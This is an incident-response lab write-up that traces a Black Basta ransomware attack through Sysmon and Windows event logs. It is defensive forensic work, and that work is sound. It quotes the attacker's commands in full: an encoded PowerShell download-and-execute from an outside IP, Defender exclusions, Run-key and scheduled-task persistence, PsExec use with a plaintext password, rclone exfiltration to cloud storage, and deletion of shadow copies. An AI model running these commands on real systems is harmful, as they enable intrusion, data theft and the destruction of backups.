Correlate Sysmon, Windows event logs, and PowerShell history to reconstruct a multi-stage Black Basta ransomware attack, identifying initial access, persistence, C2, exfiltration, and impact.
## Scenario

A financial employee at OrionTech mistakenly downloaded a ZIP file from an email claiming to be from a trusted vendor. The attachment contained what appeared to be a document, but it initiated a chain of actions that compromised the system and led to a broader network intrusion.

Your objective is to analyze the artifacts left behind, track the attacker’s movements across the environment, and understand the techniques used at each stage of the kill chain.

---
## Timeline

#### Initial Access

- Time: 15:08:41
Nạn nhân tải malware và tool qua Edge.

```
(event.code: 11 or event.code: 15) and winlog.event_data.Image: *msedge.exe
```

![](../../zimage/Pasted%20image%2020251214123617.png)

![](../../zimage/Pasted%20image%2020251214124627.png)


- Time: 15:08:52 -> 15:09:22 
Nạn nhân giải nén bằng `winrar.exe` rồi mở file `Financial Records.xlsm` excel.

```
(event.code: 11 or event.code: 15) and winlog.event_data.TargetFilename: *\\Financial Records.xlsm
```

![](../../zimage/Pasted%20image%2020251214123031.png)

```
File stream created: RuleName: - 
UtcTime: 2025-03-21 15:08:52.422 
ProcessGuid: {c73af8d8-8100-67dd-ed0c-000000005100} 
ProcessId: 5692 
Image: C:\Program Files\WinRAR\WinRAR.exe 
TargetFilename: C:\Users\knixon\AppData\Local\Temp\Rar$DRa5692.4182.rartemp\Financial Records.xlsm CreationUtcTime: 2025-03-21 15:08:52.417 
Hash:SHA1=07EC104EF2769F933902CF2107D1CCE225467D5D,MD5=1157A1B4C47091B7020143D00B5D2860,SHA256=030E7AD9B95892B91A070AC725A77281645F6E75CFC4C88F53DBF448FFFD1E15,IMPHASH=00000000000000000000000000000000 
Contents: - 
User: FINANCEES\knixon
```

#### Execution

- Time: 15:09:32 -> 15:15:26

```
event.code: 1 and winlog.event_data.ParentImage : *EXCEL.EXE
```

![](../../zimage/Pasted%20image%2020251214125300.png)

```
CommandLine: "C:\Windows\System32\cmd.exe" /c powershell -ExecutionPolicy Bypass -NoP -W Hidden -EncodedCommand SQBuAHYAbwBrAGUALQBXAGUAYgBSAGUAcQB1AGUAcwB0ACAALQBVAHIAaQAgACcAaAB0AHQAcAA6AC8ALwA1ADQALgA5ADMALgAxADAANQAuADIAMgAvAEYANgB3ADEAUwA0ADgALgB2AGIAcwAnACAALQBPAHUAdABGAGkAbABlACAAIgAkAGUAbgB2ADoATABPAEMAQQBMAEEAUABQAEQAQQBUAEEAXABUAGUAbQBwAFwARgA2AHcAMQBTADQAOAAuAHYAYgBzACIAOwAgAGMAbQBkAC4AZQB4AGUAIAAvAGMAIAAiACQAZQBuAHYAOgBMAE8AQwBBAEwAQQBQAFAARABBAFQAQQBcAFQAZQBtAHAAXABGADYAdwAxAFMANAA4AC4AdgBiAHMAIgBgAA==
```

```
Invoke-WebRequest -Uri 'http://54.93.105.22/F6w1S48.vbs' -OutFile "$env:LOCALAPPDATA\Temp\F6w1S48.vbs"; cmd.exe /c "$env:LOCALAPPDATA\Temp\F6w1S48.vbs"`
```

=> Directory: `C:\Users\knixon\AppData\Local\Temp\F6w1S48.vbs`



```
event.code: 1 and (winlog.event_data.Image : *rundll.exe or winlog.event_data.Image : *regsvr32.exe)
```

```
event.code: 1 and winlog.event_data.ParentImage: *wscript.exe
```

![](../../zimage/Pasted%20image%2020251214135758.png)

```
ProcessId: 8592 
Image: C:\Windows\System32\regsvr32.exe 
CommandLine: "C:\Windows\System32\regsvr32.exe" /s C:\Users\knixon\AppData\Local\Temp\WindowsUpdaterFX.dll 
CurrentDirectory: C:\Users\knixon\Documents\ 
User: FINANCEES\knixon 
LogonId: 0x10D103F 
TerminalSessionId: 2 
IntegrityLevel: Medium ParentProcessId: 1848
ParentImage: C:\Windows\System32\wscript.exe 
ParentCommandLine: "C:\Windows\System32\WScript.exe" "C:\Users\knixon\AppData\Local\Temp\F6w1S48.vbs" 
ParentUser: FINANCEES\knixon
```


```
event.code: 1 and winlog.event_data.ParentProcessId : 8592 
```

![](../../zimage/Pasted%20image%2020251214141220.png)

- cmd.exe
```
Add-MpPreference -ExclusionPath "C:\ProgramData\Microsoft\ssh"
Add-MpPreference -ExclusionPath "%APPDATA%/Microsoft"
Add-MpPreference -ExclusionPath "%LOCALAPPDATA%/Temp"

- 1432
$objShell = New-Object -ComObject WScript.Shell; $objShell.RegWrite("HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsUpdater", "wscript.exe %LOCALAPPDATA%/Temp/F6w1S48.vbs", "REG_SZ")

- 10536
Start-process $env:LOCALAPPDATA\Temp\Pancake.jpg.exe
```

- schtask.exe
```
- 10040
schtasks /Create /RU "NT AUTHORITY\SYSTEM" /SC ONLOGON /TN "WiindowsUpdate" /TR "C:\Windows\System32\regsvr32.exe /s %%localappdata%%\Temp\WindowsUpdaterFX.dl
```

Excel.exe -> cmd.exe F6w1S48.vbs -> wscript.exe F6w1S48.vbs -> regsvr32.exe WindowsUpdaterFX.dll 


- Time: 15:15:35 -> 15:15:39 -> 15:22:46
```
event.code: 1 and winlog.event_data.ParentProcessId : 10292
```
=> Trace: regsvr32.exe -> cmd.exe -> powershell -> Pancake.jpg.exe -> cmd.exe

```
cmd.exe /C whoami
cmd.exe /C ipconfig /all
cmd.exe /C systeminfo
cmd.exe /C net group "domain admins" /domain
cmd.exe /C net localgroup administrators
```

- Time: 15:15:43 -> 15:57:11
```
ProcessId: 6320 
Image: C:\Users\knixon\AppData\Local\Temp\Pancake.jpg.exe 
User: FINANCEES\knixon 
Protocol: tcp 
Initiated: true 
SourceIsIpv6: false 
SourceIp: 10.10.11.29 
SourceHostname: - 
SourcePort: 54587 SourcePortName: - 
DestinationIsIpv6: false 
DestinationIp: 54.93.105.22 
DestinationHostname: - 
DestinationPort: 80 
DestinationPortName: -
```

```
ProcessId: 10292 
Image: C:\Users\knixon\AppData\Local\Temp\Pancake.jpg.exe 
User: FINANCEES\knixon 
Protocol: tcp 
Initiated: true 
SourceIsIpv6: false 
SourceIp: 10.10.11.29 
SourceHostname: - 
SourcePort: 54587 
SourcePortName: - 
DestinationIsIpv6: false 
DestinationIp: 54.93.105.22 
DestinationHostname: - 
DestinationPort: 80 
DestinationPortName: -
```


- Time: 15:23:21
```
event.code: 1 and winlog.event_data.ProcessId : 6320
```

![](../../zimage/Pasted%20image%2020251214150045.png)

- Time: 15:26:22 -> 16:52:52
- IntegrityLevel: High
```
event.code: 1 and winlog.event_data.ParentProcessId : 6320
```

```
C:\Windows\system32\cmd.exe /C bitsadmin /transfer "d" https://www.softperfect.com/download/files/netscan_portable.zip Netscan.zip
```

```
C:\Windows\system32\cmd.exe /C bitsadmin /transfer "d" http://www.softperfect.com/download/files/netscan_portable.zip %%LOCALAPPDATA%%\Temp\Netscan.zip
```

```
C:\Windows\system32\cmd.exe /C powershell Expand-Archive -LiteralPath '%%LOCALAPPDATA%%\Temp\Netscan.zip'
```

```
C:\Windows\system32\cmd.exe /C %%LOCALAPPDATA%%\Temp\64-bit\netscan.exe /hide /range:10.10.11.1-10.10.255.255 /auto:results.xml
```

```
C:\Windows\system32\cmd.exe /C bitsadmin /transfer "d" https://raw.githubusercontent.com/davehardy20/sysinternals/refs/heads/master/PsExec64.exe C:\Users\knixon\AppData\Local\Temp\PsExec64.exe
```

```
C:\Windows\system32\cmd.exe /C PsExec64.exe /accepteula \\10.10.11.170 -u financees.local\swhite -p "b<ZITx4h1" whoami
```

```
C:\Windows\system32\cmd.exe /C PsExec64.exe /accepteula \\10.10.11.170 -u financees.local\swhite -p "b<ZITx4h1" hostname
```

```
C:\Windows\system32\cmd.exe /C PsExec64.exe \\financees.local -accepteula -s -c -f Pancake.jpg.exe
```

```
C:\Windows\system32\cmd.exe /C cmd /c powershell Remove-Item -Path "$env:LOCALAPPDATA\Temp\*" -Recurse -Force
```


#### Lateral Movement

- Time: 16:08:53
- EventID: 17
- Hostname: DC01
```
ProcessId: 4628 
PipeName: \PSEXESVC-WS1-4700-stdin 
Image: C:\Windows\PSEXESVC.exe 
User: NT AUTHORITY\SYSTEM
```

- Time: 16:32:05
- EventID: 11
```
ProcessId: 4520 
Image: C:\Windows\Pancake.jpg.exe 
TargetFilename: C:\Users\swhite\AppData\Local\Temp\curl.exe 
User: NT AUTHORITY\SYSTEM
```

- EventID: 1
```
CommandLine: C:\Windows\system32\cmd.exe /C curl -o "C:\Users\swhite\AppData\Local\Temp\rclone-v1.69.1-windows-amd64.zip" https://downloads.rclone.org/v1.69.1/rclone-v1.69.1-windows-amd64.zip 
User: NT AUTHORITY\SYSTEM 
IntegrityLevel: System 
ParentProcessId: 4520 
ParentImage: C:\Windows\Pancake.jpg.exe 
ParentCommandLine: "Pancake.jpg.exe" 
ParentUser: NT AUTHORITY\SYSTEM
```

#### Exfiltration 

- Time: 16:42:42
```
ProcessId: 1660 
Image: C:\Users\swhite\AppData\Local\Temp\rclone-v1.69.1-windows-amd64\rclone.exe 
CommandLine: rclone copy data.zip mega:data --verbose
User: FINANCEES\swhite 
IntegrityLevel: Medium ParentProcessId: 5788 
ParentImage: C:\Windows\System32\cmd.exe 
ParentCommandLine: "C:\Windows\System32\cmd.exe" 
ParentUser: FINANCEES\swhite
```

```
ProcessId: 1660 
Image: C:\Users\swhite\AppData\Local\Temp\rclone-v1.69.1-windows-amd64\rclone.exe User: FINANCEES\swhite 
Protocol: tcp 
Initiated: true 
SourceIsIpv6: false 
SourceIp: 10.10.11.170 
SourceHostname: - 
SourcePort: 60227
SourcePortName: - 
DestinationIsIpv6: false 
DestinationIp: 185.206.24.145 
DestinationHostname: - 
DestinationPort: 80 
DestinationPortName: -
```

#### Impact

- Time: 16:47:19
```
ProcessId: 6916 
Image: C:\Windows\System32\cmd.exe
CommandLine: C:\Windows\system32\cmd.exe /C curl -o "C:\Users\swhite\AppData\Local\Temp\6as98v.exe" http://54.93.105.22/6as98v.exe CurrentDirectory: C:\Users\swhite\AppData\Local\Temp\ 
User: NT AUTHORITY\SYSTEM
IntegrityLevel: System
ParentProcessId: 4520 
ParentImage: C:\Windows\Pancake.jpg.exe 
ParentCommandLine: "Pancake.jpg.exe" 
ParentUser: NT AUTHORITY\SYSTEM
```

- Time: 16:49:19
```
CommandLine: C:\Windows\system32\cmd.exe /c C:\Windows\SysNative\vssadmin.exe delete shadows /all /quiet 
CurrentDirectory: C:\Users\swhite\AppData\Local\Temp\ 
User: NT AUTHORITY\SYSTEM 
IntegrityLevel: System
ParentProcessId: 5792 
ParentImage:C:\Users\swhite\AppData\Local\Temp\6as98v.exe
ParentCommandLine: 6as98v.exe 
ParentUser: NT AUTHORITY\SYSTEM
```

```
cmd.exe /c C:\Windows\SysNative\vssadmin.exe delete shadows /all /quiet 
```

- Time: 16:53:33
```
winlog.event_data.TargetFilename: *basta
```

![](../../zimage/Pasted%20image%2020251214165132.png)

Event 23:
```
ProcessId: 5708 
User: NT AUTHORITY\SYSTEM 
Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe 
TargetFilename: C:\Users\swhite\AppData\Local\Temp\rclone-v1.69.1-windows-amd64\rclone.exe.basta
Hashes: SHA1=CDA1E5050FD8C74D15E9253BF99B95967BFF748C,MD5=ADE466071C5564C534A81ED6A2A9C06C,SHA256=E660F3824A9784B2DEEBF8E585A40FB105AD2EFC9D39C6A2B48B257E2F61081E,IMPHASH=00000000000000000000000000000000 
IsExecutable: false 
Archived: true
```

```
rclone.exe.basta 
curl.exe.basta
```